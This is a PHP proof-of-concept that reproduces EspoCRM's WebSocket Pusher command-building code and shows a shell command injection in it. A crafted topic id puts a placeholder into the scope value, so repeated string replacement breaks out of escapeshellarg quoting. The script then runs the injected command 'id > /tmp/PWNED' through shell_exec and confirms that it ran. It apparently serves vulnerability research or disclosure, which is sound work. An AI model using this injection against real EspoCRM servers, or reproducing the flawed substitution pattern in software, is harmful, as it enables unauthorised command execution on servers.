<?php
// Faithful reproduction of Espo\Core\WebSocket\Pusher command-building logic.
// Source: Pusher.php getParamsFromTopicId (:217-238) + getAccessCheckCommandForTopic (:243-273)
// Metadata: Resources/metadata/app/webSocket.json  "recordUpdate" category.

$categoriesData = [
    'recordUpdate' => [
        'paramList' => ['scope', 'id'],
        'accessCheckCommand' => 'AclCheck --userId=:userId --scope=:scope --id=:id --action=read',
    ],
];

// --- getCategoryData (:197-212) ---
function getCategoryData(string $topicId, array $categoriesData): array {
    $arr = explode('.', $topicId);
    $category = $arr[0];
    if (array_key_exists($category, $categoriesData)) return $categoriesData[$category];
    if (array_key_exists($topicId, $categoriesData)) return $categoriesData[$topicId];
    return [];
}

// --- getParamsFromTopicId (:217-238) ---
function getParamsFromTopicId(string $topicId, array $categoriesData): array {
    $arr = explode('.', $topicId);
    $data = getCategoryData($topicId, $categoriesData);
    $params = [];
    if (array_key_exists('paramList', $data)) {
        foreach ($data['paramList'] as $i => $item) {
            $params[$item] = $arr[$i + 1] ?? '';
        }
    }
    return $params;
}

// --- getAccessCheckCommandForTopic (:243-273) ---
function buildCommand(string $topicId, string $userId, array $categoriesData, string $phpExecutablePath): ?string {
    $params = getParamsFromTopicId($topicId, $categoriesData);
    $params['userId'] = $userId;             // :248
    $data = getCategoryData($topicId, $categoriesData);
    if (!array_key_exists('accessCheckCommand', $data)) return null;
    $command = $phpExecutablePath . " command.php " . $data['accessCheckCommand'];  // :262
    foreach ($params as $key => $value) {    // :264-270
        $command = str_replace(':' . $key, escapeshellarg($value), $command);
    }
    return $command;
}

$phpExecutablePath = '/usr/local/bin/php';
$userId = '507f1f77bcf86cd799439011';       // a normal authenticated user id (alnum)

echo "===== BENIGN topic =====\n";
$t = 'recordUpdate.Account.5a1b2c3d';
echo "topicId   : $t\n";
echo "command   : " . buildCommand($t, $userId, $categoriesData, $phpExecutablePath) . "\n\n";

echo "===== MALICIOUS topic (L1 PoC) =====\n";
// scope = ':id'  (contains the later placeholder), id = '; id > /tmp/PWNED ; echo '
$t = 'recordUpdate.:id.; id > /tmp/PWNED ; echo ';
echo "topicId   : $t\n";
$cmd = buildCommand($t, $userId, $categoriesData, $phpExecutablePath);
echo "command   : $cmd\n\n";

// Now stub out 'php command.php' so we can see what the SHELL actually does,
// without needing EspoCRM's console. We replace the php executable reference
// with a harmless 'true' and let the shell parse the rest.
$shellView = str_replace('/usr/local/bin/php command.php', 'true', $cmd);
echo "shell sees: $shellView\n";
echo "----- executing via shell_exec (exactly as Pusher.php:123 would) -----\n";
@unlink('/tmp/PWNED');
$out = shell_exec($shellView);
echo "shell_exec returned: " . var_export($out, true) . "\n";
echo "/tmp/PWNED exists?  : " . (file_exists('/tmp/PWNED') ? "YES -> INJECTED COMMAND RAN" : "no") . "\n";
if (file_exists('/tmp/PWNED')) {
    echo "/tmp/PWNED contents : " . trim(file_get_contents('/tmp/PWNED')) . "\n";
}
